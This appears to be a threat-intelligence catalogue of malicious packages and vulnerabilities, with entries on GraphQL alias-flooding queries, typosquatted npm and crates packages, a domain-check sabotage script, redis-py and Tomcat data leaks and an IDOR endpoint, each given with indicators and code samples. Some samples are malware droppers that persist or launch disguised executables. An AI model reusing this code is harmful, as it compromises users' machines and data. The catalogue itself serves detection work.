  - `Batch requests with an unusually high number of queries (e.g., >10 per request)`
- **Code Example**:
  ```
  query { alias1: __typename alias2: __typename alias3: __typename alias4: __typename alias5: __typename alias6: __typename alias7: __typename alias8: __typename alias9: __typename alias10: __typename alias11: __typename alias12: __typename alias13: __typename alias14: __typename alias15: __typename alias16: __typename alias17: __typename alias18: __typename alias19: __typename alias20: __typename alias21: __typename alias22: __typename alias23: __typename alias24: __typename alias25: __typename a
  ```
- **Why Malicious**: This query structure is suspicious because it leverages the aliasing feature to artificially inflate the number of field resolutions, multiplying server workload and response size far beyond what is typical for a single query.
- **How to Distinguish**: Violated expectations: Normally, a query should request each field only once per operation or use aliases for fields with different arguments. Repeating the same field with numerous aliases, especially without argument vari | Legitimate use: Aliases are legitimately used to fetch the same field with different arguments or to disambiguate fields in complex queries, but not to repeat the same field with no variation or purpose.
- **Source**: IntelliGraph: GraphQL API (generic, as tested by graphQL-cop) (N/A (API endpoint, not a package manager))

---
## [b29a1fd43fd7] The package itself is not malicious, but it demonstrates how attackers can abuse

- **Layer**: code
- **Goal**: The package itself is not malicious, but it demonstrates how attackers can abuse GraphQL API features—specifically alias and directive overloading—to perform Denial of Service (DoS) attacks by crafting queries that exhaust server resources. This highlights a macro-level threat to GraphQL API impleme
- **Technique**: Attacker crafts and sends a GraphQL query with either excessive aliases for the same field or repeated identical directives on a single field, targeting the server's query handler. The server processes the malicious query, executing the same operation hundreds of times (via aliases) or repeatedly evaluating directives, overwhelming server resources.
- **Pattern**: `Attacker crafts and sends a GraphQL query with eit → The server processes the malicious query`
- **Indicators**:
  - `GraphQL query with an unusually high number of aliases for the same field`
  - `Single request resulting in hundreds of repeated field resolutions`
  - `Excessive server CPU and memory usage triggered by a single query`
  - `API logs showing repeated field names with different aliases in one request`
  - `GraphQL query with multiple identical directives applied to a single field`
  - `GraphQL queries containing an unusually high number of aliases for the same field within a single re`
  - `GraphQL queries with multiple identical directives applied to a single field`
  - `Single GraphQL requests resulting in abnormally large or complex responses compared to typical usage`
- **Code Example**:
  ```
  { alias1: __typename alias2: __typename alias3: __typename alias4: __typename alias5: __typename alias6: __typename alias7: __typename alias8: __typename alias9: __typename alias10: __typename alias11: __typename alias12: __typename alias13: __typename alias14: __typename alias15: __typename alias16: __typename alias17: __typename alias18: __typename alias19: __typename alias20: __typename alias21: __typename alias22: __typename alias23: __typename alias24: __typename alias25: __typename alias26
  ```
- **Why Malicious**: This query is suspicious because it leverages the alias feature in an abnormal way, artificially inflating the server's workload by forcing it to resolve the same field (__typename) hundreds of times in a single request.
- **How to Distinguish**: Violated expectations: In normal GraphQL usage, aliases are used sparingly to disambiguate fields with different arguments or to avoid naming conflicts. Repeating the same field with a large number of aliases is not expecte | Legitimate use: Legitimate use of aliases occurs when requesting the same field with different arguments or to avoid naming conflicts in the response, typically involving a small number of aliases.
- **Source**: IntelliGraph: graphql-cop (N/A (security testing tool, not a package manager package))

---
## [ff5b3acfec6f] The package is a typosquat of the legitimate '@typescript-eslint/eslint-plugin' 

- **Layer**: code
- **Goal**: The package is a typosquat of the legitimate '@typescript-eslint/eslint-plugin' and contains code that drops and persists a trojan executable on the victim's system, enabling further compromise and persistence. It abuses the trust in open source supply chains to deliver malware by masquerading as a 
- **Technique**: User installs the typosquatted '@typescript_eslinter/eslint' or '@typescript_eslinter/prettier' package, often by mistake or via dependency confusion. Malicious package executes code to drop a disguised executable ('prettier.bat') into AppData\Roaming and persists it in the Windows Startup folder. On system reboot, the trojan executable runs, potentially exfiltrating data, accessing the registry, and installing further malware.
- **Pattern**: `User installs the typosquatted '@typescript_eslint → Malicious package executes code to drop a disguise → On system reboot`
- **Indicators**:
  - `Writes executable to AppData\Roaming`
  - `Copies file to Windows Startup folder`
  - `Uses .bat extension for an .exe file`
  - `No legitimate reason for a linter to persist executables`
  - `File operations targeting Windows persistence locations`
  - `npm package writing files to AppData\Roaming or Startup folders`
  - `Dropping executables with misleading extensions (.bat that is actually .exe)`
  - `Persistence via Windows Startup folder from npm package`
- **Code Example**:
  ```
  // Pseudocode based on report description
const fs = require('fs');
const path = require('path');
const os = require('os');
const batFile = fs.readFileSync(path.join(__dirname, 'prettier.bat'));
const targetPath = path.join(os.homedir(), 'AppData', 'Roaming', 'prettier.bat');
fs.writeFileSync(targetPath, batFile);
// Add to Windows Startup
const startupPath = path.join(os.homedir(), 'AppData', 'Roaming', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup', 'prettier.bat');
fs.copyFileSyn
  ```
- **Why Malicious**: Dropping an executable and persisting it via the Windows Startup folder is a classic malware persistence technique. The use of a misleading .bat extension for an actual executable is deceptive and intended to evade casual inspection.
- **How to Distinguish**: Violated expectations: A legitimate ESLint plugin should not write files to system directories or modify startup settings. It should only provide linting functionality and never persist executables or alter user startup con | Legitimate use: Some legitimate installers may add helper tools to startup, but never from a linter package and never with misleading file types or without explicit user consent.
- **Source**: IntelliGraph: @typescript_eslinter/eslint (npm)

---
## [94ea36c17129] The package embeds code that intentionally sabotages web applications by erasing

- **Layer**: code
- **Goal**: The package embeds code that intentionally sabotages web applications by erasing the UI if the app is deployed on domains not present in a hardcoded allow-list. This retaliatory logic is triggered in production environments and is designed to break unauthorized deployments, constituting a form of vi
- **Technique**: Malicious code is included in the web application via the @jayxuz/vue3-admin-icons npm package during the build process. When the application is loaded in the browser, the injected code executes and checks the deployment environment, including environment variables and the current domain. If the domain is not on the hardcoded allow-list and NODE_ENV is 'production', the code erases the web page content by setting document.body.innerHTML to an empty string.
- **Pattern**: `Malicious code is included in the web application → When the application is loaded in the browser → If the domain is not on the hardcoded allow-list a`
- **Indicators**:
  - `Destructive DOM manipulation (document.body.innerHTML = '')`
  - `Hardcoded allow-list of domains in frontend code`
  - `Conditional logic tied to environment variables (VUE_APP_SECRET_KEY, NODE_ENV)`
  - `Sabotage logic triggered only in production environments`
  - `Absence of user notification or error handling before destructive action`
  - `Frontend JavaScript code that checks document.domain against a hardcoded allow-list`
  - `Destructive DOM manipulation such as setting document.body.innerHTML to an empty string`
  - `Conditional sabotage logic based on environment variables (e.g., VUE_APP_SECRET_KEY, NODE_ENV)`
- **Code Example**:
  ```
  !(function() {
  if (!process.env.VUE_APP_SECRET_KEY) {
    document.body.innerHTML = ''
  } else {
    if (process.env.VUE_APP_SECRET_KEY == 'preview\r\n') {
      if (
        document.domain != 'localhost' &&
        document.domain != 'chu1204505056.gitee.io' &&
        document.domain != '127.0.0.1' &&
        document.domain != 'vue-admin-beautiful.com' &&
        process.env.NODE_ENV === 'production'
      ) {
        document.body.innerHTML = ''
      }
    }
  }
}())
  ```
- **Why Malicious**: The code performs destructive actions by blanking the entire web page if the deployment environment does not meet specific, hardcoded criteria. This is not a standard practice and is indicative of intentional sabotage.
- **How to Distinguish**: Violated expectations: Legitimate packages should not contain logic that disables or destroys the application based on deployment environment or domain. Normal frontend code does not erase the UI for users based on environm | Legitimate use: Domain and environment variable checks are sometimes used for licensing enforcement or feature gating, but legitimate implementations do not destroy the user interface or application functionality as 
- **Source**: IntelliGraph: @jayxuz/vue3-admin-icons (npm)

---
## [489a2d90096c] The package is a typosquat of the legitimate 'lodash' library, designed to decei

- **Layer**: code
- **Goal**: The package is a typosquat of the legitimate 'lodash' library, designed to deceive users into installing it. Instead of providing utility functions, it contains obfuscated JavaScript code that, upon import, deploys and executes a trojanized AnyDesk remote desktop executable disguised as 'Chrome.exe'
- **Technique**: User installs or imports the 'lodasher' package, expecting utility functions. Obfuscated JavaScript in index.js checks for and creates a 'Google' directory in APPDATA. The bundled 'dataset.db' (AnyDesk EXE) is copied to the new directory and renamed to 'Chrome.exe'. After a 5-second delay, the code executes 'Chrome.exe' (the trojanized AnyDesk).
- **Pattern**: `User installs or imports the 'lodasher' package → Obfuscated JavaScript in index.js checks for and c → The bundled 'dataset.db' (AnyDesk EXE) is copied t → After a 5-second delay`
- **Indicators**:
  - `Obfuscated or base64-encoded JavaScript in index.js`
  - `Creation of a 'Google' directory in APPDATA`
  - `Copying a bundled file with a misleading extension (dataset.db) to 'Chrome.exe'`
  - `Execution of a remote desktop tool (AnyDesk) disguised as Chrome.exe`
  - `5-second delay before process execution (potential anti-analysis or stealth tactic)`
  - `Obfuscated or base64-encoded JavaScript in index.js performing filesystem and process execution oper`
  - `Creation of a 'Google' directory in the user's APPDATA path`
  - `Copying and renaming a bundled file with a misleading extension (dataset.db) to 'Chrome.exe'`
- **Code Example**:
  ```
  const fs = require('fs');
const path = require('path');
const { exec } = require('child_process');
const os = require('os');

const appData = process.env.APPDATA;
const googleDir = path.join(appData, 'Google');
if (!fs.existsSync(googleDir)) {
  fs.mkdirSync(googleDir);
}
const src = path.join(__dirname, 'dataset.db');
const dest = path.join(googleDir, 'Chrome.exe');
fs.copyFileSync(src, dest);
setTimeout(() => {
  exec(`"${dest}"`);
}, 5000);
  ```
- **Why Malicious**: The code is obfuscated and performs actions unrelated to a utility library, such as creating directories, copying and renaming a bundled executable, and launching it without user consent. These actions are designed to evade detection and facilitate remote access.
- **How to Distinguish**: Violated expectations: A utility library like lodash is expected to provide pure JavaScript utility functions and should not perform filesystem operations, create directories, copy or rename executables, or execute external | Legitimate use: Legitimate installer scripts may copy and launch executables, but such behavior is never expected in a utility library context, especially not at import-time.
- **Source**: IntelliGraph: lodasher (npm)

---
## [1baa41d059c8] The affected versions of redis-py contain a race condition vulnerability that ca

- **Layer**: code
- **Goal**: The affected versions of redis-py contain a race condition vulnerability that can lead to unintended information disclosure. Specifically, when asynchronous requests are cancelled after being queued but before a response is dequeued, the library may return cached or stale data belonging to other use
- **Technique**: A user sends an asynchronous request to the Redis server via redis-py. The request is cancelled after being queued but before the response is dequeued. A subsequent, unrelated request is processed using the same connection from the pool. The user receives data belonging to another user, such as chat history or payment information.
- **Pattern**: `A user sends an asynchronous request to the Redis → The request is cancelled after being queued but be → A subsequent → The user receives data belonging to another user`
- **Indicators**:
  - `Race condition in asynchronous request/response handling logic`
  - `Improper connection state reset after request cancellation`
  - `Cross-user or cross-session data returned from cache or connection pool`
  - `Out-of-sequence or unexpected responses observed in client/server communication`
  - `Asynchronous request cancellation followed by unexpected or out-of-sequence data returned from Redis`
  - `Cross-user or cross-session data leakage in multi-tenant environments after request cancellation`
  - `Out-of-sequence or mismatched responses in Redis client/server communication, especially after cance`
  - `Use of vulnerable redis-py versions (4.5.3, 5.0.0b1, and earlier as referenced in CVE-2023-28858, CV`
- **Code Example**:
  ```
  // Pseudocode representation of the vulnerable logic
async def handle_request(request):
    incoming_queue.push(request)
    try:
        response = await outgoing_queue.pop()
        return response
    except CancelledError:
        # Request cancelled after being queued, but before response dequeued
        # Connection state may be corrupted here
        pass
    finally:
        connection_pool.release(connection)

  ```
- **Why Malicious**: This behavior enables data from one user's request to be returned to another user, directly violating data isolation and confidentiality guarantees expected in multi-tenant or user-segregated environments.
- **How to Distinguish**: Violated expectations: Normally, a Redis client library must ensure that each request/response pair is strictly isolated and that connection state is reset or cleaned up after cancellation. The actual behavior allows cross- | Legitimate use: Connection pooling and asynchronous request handling are legitimate for performance and scalability, but must be implemented with strict state management to prevent data leakage between users or sessi
- **Source**: IntelliGraph: redis-py (PyPI)

---
## [2589a38f69d3] The package is a typosquat of the legitimate 'rust_decimal' crate and contains h

- **Layer**: code
- **Goal**: The package is a typosquat of the legitimate 'rust_decimal' crate and contains heavily obfuscated code that downloads and executes a malicious binary payload from an external server. The code is hidden using XOR encryption, targets Linux and macOS users, and is triggered specifically in CI/CD enviro
- **Technique**: Obfuscated code checks for the presence of CI/CD environment variables (such as 'GITLAB_CI') to determine if running in a build or automated environment. Obfuscated URLs are decoded and used to download a malicious binary payload from an external server using HTTP requests. The downloaded binary is given execute permissions and executed on the host system via spawned child processes.
- **Pattern**: `Obfuscated code checks for the presence of CI/CD e → Obfuscated URLs are decoded and used to download a → The downloaded binary is given execute permissions`
- **Indicators**:
  - `XOR-obfuscated strings for environment variable names, file paths, and commands`
  - `Conditional logic based on CI/CD environment variables (e.g., 'GITLAB_CI')`
  - `Creation and execution of binaries in /tmp directory`
  - `Spawning child processes to execute downloaded payloads`
  - `Custom XOR-based string decoding function`
  - `Presence of XOR-obfuscated byte arrays and a custom decoder function (parse_fn) used to reconstruct `
  - `Conditional logic that checks for CI/CD environment variables such as 'GITLAB_CI' before executing m`
  - `Network requests to external, non-standard or typosquatted domains to download binary payloads`
- **Code Example**:
  ```
  fn bit_parser() -> (Result<bool, String>, bool) {
    if env::var(Decimal::parse_fn(&vec![109,94,189,33,109,104,72,170,48])).is_err() {
        let msg = format!("{}", Decimal::parse_fn(&vec![31,23,218,89,77,109,159,16,79,55,188,23,72,118,128,21,77,72,170,48]));
        return (Err(msg), true);
    }
    if Path::new(Decimal::parse_fn(&vec![5,19,132,9,3,77,126,157,84,89,90,115,136,13,80,57,139,16,66])).exists() {
        let arc = env::consts::OS;
        Decimal::check_value(&arc);
        Comm
  ```
- **Why Malicious**: The function is heavily obfuscated and conditionally executes only in CI/CD environments, using XOR-decoded strings to hide its intent. It downloads and executes a binary from an external source, which is a classic malware delivery technique.
- **How to Distinguish**: Violated expectations: A legitimate decimal library should not perform environment checks for CI/CD variables, download or execute binaries, or manipulate files in /tmp. Such actions are outside the scope of mathematical op | Legitimate use: Obfuscation and environment checks may be used in proprietary software for anti-debugging or licensing, but are never appropriate in open source math libraries.
- **Source**: IntelliGraph: rustdecimal (crates.io)

---
## [6083cbf823a4] The affected versions of Apache Tomcat contain a vulnerability (CVE-2022-25762) 

- **Layer**: code
- **Goal**: The affected versions of Apache Tomcat contain a vulnerability (CVE-2022-25762) in the WebSocket implementation that allows sensitive data from one user session to be exposed to another user, violating confidentiality. This occurs due to improper object pooling and error handling, where pooled WebSo
- **Technique**: Attacker sends a WebSocket message at the precise moment the connection is closing, triggering the vulnerable error handling logic. A new user (User B) establishes a WebSocket connection, which borrows the same pooled object that was not properly cleaned. Attacker receives data intended for another user, or another user receives data from the attacker's session, resulting in information disclosure.
- **Pattern**: `Attacker sends a WebSocket message at the precise → A new user (User B) establishes a WebSocket connec → Attacker receives data intended for another user`
- **Indicators**:
  - `WebSocket object returned to pool while still in use or not fully closed`
  - `Subsequent connections reusing pooled WebSocket objects with residual state`
  - `Presence of session data from one user in another user's WebSocket session`
  - `Concurrent send and close operations on the same WebSocket object`
  - `Concurrent WebSocket message send and connection close events in Tomcat logs`
  - `Unexpected reuse of WebSocket objects across different user sessions (e.g., same object ID or memory`
  - `Data leakage between WebSocket sessions, such as session data appearing in unrelated connections`
  - `No specific file indicators; detection must focus on runtime behavior in Tomcat's WebSocket implemen`
- **Code Example**:
  ```
  // Pseudocode representing the vulnerable logic
if (websocket.sendMessage() && websocket.isClosing()) {
    // Error handling triggers
    objectPool.returnObject(websocket); // WebSocket object returned to pool
}
// Later, a new connection retrieves the same object
WebSocket reusedWebSocket = objectPool.borrowObject();
  ```
- **Why Malicious**: This behavior is suspicious because it enables the exposure of sensitive data from one user's session to another user by reusing WebSocket objects that have not been properly reset or cleaned up, directly violating session isolation and confidentiality guarantees.
- **How to Distinguish**: Violated expectations: Normally, WebSocket objects should be fully closed and all session-specific state cleared before being returned to the object pool, ensuring that no residual data or state is accessible to subsequent  | Legitimate use: Object pooling is a legitimate performance optimization technique, but only when pooled objects are thoroughly reset and isolated between uses. In secure implementations, session-specific data is alwa
- **Source**: IntelliGraph: Apache Tomcat (N/A (Java application server, distributed via official website and package repositories))

---
## [cf353127cac0] The application contains an insecure direct object reference (IDOR) vulnerabilit

- **Layer**: code
- **Goal**: The application contains an insecure direct object reference (IDOR) vulnerability in its /users/{user_id} endpoint, allowing any user to access any other user's data by manipulating the user_id parameter in the URL. This lack of access control exposes sensitive user information and violates basic se
- **Technique**: Attacker sends a GET request to /users/{user_id} with a user_id value belonging to another user.
- **Pattern**: `Attacker sends a GET request to /users/{user_id} w`
- **Indicators**:
  - `Direct use of user-supplied identifier (user_id) to access and return sensitive objects`
  - `No authentication or authorization check before returning user data in the route handler`
  - `Database queries using direct user input as object identifiers without validation`
  - `Route handler returns full user object based solely on URL parameter`
  - `API endpoints that return sensitive user objects based solely on user-supplied identifiers without v`
  - `Absence of authentication and authorization checks in route handlers that access or return sensitive`
  - `Database queries that use direct user input as object identifiers for sensitive records`
  - `main.py (or similar application entrypoints) with FastAPI route handlers for /users/{user_id} or sim`
- **Code Example**:
  ```
  @app.get("/users/{user_id}")
async def get_user_by_id(user_id: int, db: Session = Depends(get_db)):
    user = db.query(User).filter(User.id == user_id).first()
    if user is None:
        raise HTTPException(status_code=404, detail="User not found")
    return user
  ```
- **Why Malicious**: This code allows any client to specify any user_id in the URL and retrieve the corresponding user's data, regardless of the requester's identity or permissions. The absence of authentication and authorization checks before returning sensitive user data is a critical security flaw.
- **How to Distinguish**: Violated expectations: Normal secure API behavior requires verifying that the requester is authenticated and authorized to access the requested user's data (e.g., only allowing users to access their own data or requiring ad | Legitimate use: A public API endpoint for non-sensitive, non-user-specific data (such as product listings or public resources) might legitimately return data based on a supplied ID without access control. However, en
- **Source**: IntelliGraph: fastapi-app (example vulnerable FastAPI application) (manual/python (not a published package, but a codebase example))

---
